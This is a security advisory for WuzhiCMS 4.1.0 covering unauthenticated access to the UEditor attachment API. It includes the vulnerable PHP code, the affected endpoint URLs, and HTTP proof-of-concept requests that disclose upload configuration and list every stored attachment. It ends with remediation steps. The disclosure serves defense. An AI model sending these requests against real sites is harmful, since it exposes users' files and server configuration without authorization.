# WuzhiCMS 4.1.0 — Unauthorized Attachment API Access (VULN-018)

| Field | Value |
|-------|-------|
| **Vendor** | WuzhiCMS / 五指 CMS |
| **Product** | WuzhiCMS |
| **Version** | 4.1.0 (and likely earlier) |
| **Type** | Information Disclosure / Missing Authorization |
| **CWE** | CWE-200, CWE-862 |
| **Authentication** | None (unauthenticated) |
| **Distinct from** | VULN-017 JSONP XSS (requires `&callback=` on same endpoint) |

## Summary

The front-end UEditor dispatcher `attachment/index.php::upload()` exposes `action=config`, `action=listimage`, and `action=listfile` to anonymous HTTP clients. No member or admin session is validated. Attackers can read full upload configuration and enumerate every row in the `wz_attachment` database table, obtaining direct download URLs and original filenames.

## Root cause

**File:** `coreframe/app/attachment/index.php`

The constructor (lines 15–22) only assigns a random `userkeys` cookie. Method `upload()` (lines 26–67) switches on `$action` and calls UEditor helpers with **no authentication gate**:

```php
case 'config':
    $result = $ueditor->config();
case 'listimage':
case 'listfile':
    $result = $ueditor->lists();
```

**Contrast — auth exists elsewhere in the same file:**

| Method | Auth check |
|--------|------------|
| `h5upload()` | Requires `get_cookie('_username')` or `username`; rejects guests with HTTP 101 |
| `upload_dialog()` | Requires numeric `uid` cookie |
| `upload()` UEditor actions | **None** |

This inconsistency indicates missing authorization is unintended.

**File:** `coreframe/app/attachment/libs/class/ueditor.class.php` — `lists()` (lines 172–201)

```php
$where = $q ? ' (name like "%'.$q.'%" or tags like "%'.$q.'%" )' : ' 1 ';
$lists = $db->get_list('attachment', $where, 'path,addtime,name', 0, $pagesize, $page, 'id DESC');
```

When parameter `q` is omitted, `WHERE` is literally `1` — the query returns **all attachments site-wide**, not scoped to the caller. Both `listimage` and `listfile` use the same function (no image filter).

Each result exposes:

- `url` — `ATTACHMENT_URL` + stored path (direct HTTP access)
- `title` — original filename
- `mtime` — upload Unix timestamp

## Affected endpoints

```
GET /index.php?m=attachment&f=index&v=upload&action=config
GET /index.php?m=attachment&f=index&v=upload&action=listimage&start=0&size=20
GET /index.php?m=attachment&f=index&v=upload&action=listfile&start=0&size=20
GET /index.php?m=attachment&f=index&v=upload&action=listimage&start=0&size=50&q=KEYWORD
```

Parameters:

| Param | Role |
|-------|------|
| `action` | `config`, `listimage`, or `listfile` |
| `start` | Offset for pagination (UEditor convention) |
| `size` | Page size (default 20) |
| `q` | Optional keyword search across `name` and `tags` columns |

## Proof of Concept

**PoC-1 — UEditor config (no Cookie header):**

```http
GET /index.php?m=attachment&f=index&v=upload&action=config HTTP/1.1
Host: TARGET
Accept: application/json, text/plain, */*
Connection: close
```

**Verified response excerpt** (WuzhiCMS 4.1.0, Docker, 2026-05-29):

```json
{"imageActionName":"uploadimage","imageMaxSize":2048000,
 "imageAllowFiles":[".png",".jpg",".jpeg",".gif",".bmp"],
 "fileMaxSize":51200000,
 "fileAllowFiles":[".png",".jpg",".jpeg",".gif",".bmp",".flv",".swf",
   ".mkv",".avi",".rm",".rmvb",".mpeg",".mpg",".ogg",".ogv",".mov",
   ".wmv",".mp4",".webm",".mp3",".wav",".mid",".rar",".zip",".tar",
   ".gz",".7z",".bz2",".cab",".iso",".doc",".docx",".xls",".xlsx",
   ".ppt",".pptx",".pdf",".txt",".md",".xml"],
 "catchRemoteImageEnable":true,
 "catcherLocalDomain":["127.0.0.1","localhost","img.baidu.com"],
 "imagePathFormat":"{yyyy}/{mm}/{dd}/{time}{rand:6}", ...}
```

**PoC-2 — List attachments:**

```http
GET /index.php?m=attachment&f=index&v=upload&action=listimage&start=0&size=5 HTTP/1.1
Host: TARGET
Accept: application/json, text/plain, */*
Connection: close
```

**Verified response** (clean install):

```json
{"state":"SUCCESS","list":[],"start":1,"total":"0"}
```

**Example with data** (populated site):

```json
{"state":"SUCCESS","list":[
  {"url":"http://TARGET/uploadfile/2015/05/201505131018344338.png",
   "mtime":1431483515,"title":"demo"}
],"start":1,"total":"42"}
```

**PoC-3 — Keyword search (still unauthenticated):**

```http
GET /index.php?m=attachment&f=index&v=upload&action=listimage&start=0&size=50&q=invoice HTTP/1.1
Host: TARGET
Connection: close
```

## Impact

1. **Attachment enumeration** — Direct URLs and filenames for all uploaded content (member uploads, admin media, documents).
2. **Configuration disclosure** — Allowed extensions, size limits, storage path templates, remote-fetch settings aid follow-on attacks.
3. **No privileges** — Network-reachable, no cookies, no user interaction.

**CVSS 3.1 (estimate):** `AV:N/AC:L/PR:N/UI:N/S:U/C:L/I:N/A:N` (~5.3 Medium on sites storing sensitive files)

## Not a duplicate of

- **VULN-017 / JSONP XSS** — Requires `&callback=` parameter; reflected script execution, not data enumeration.
- **Generic Baidu UEditor CVEs** — This is WuzhiCMS-specific missing auth wrapper on `attachment/index.php`.

## Remediation

1. Require valid member or admin session at the start of `upload()` before handling any `action`.
2. Scope `lists()` queries to the authenticated user's `username` (or equivalent ownership column).
3. Restrict `action=config` to authenticated editors only, or serve a minimal public config.

## References

- Verified on WuzhiCMS 4.1.0 (2026-05-29)
- Vulnerable code: `coreframe/app/attachment/index.php:26-67`, `ueditor.class.php:172-201`
- Full PoC report: `POC_VERIFICATION_REPORT.md` §7
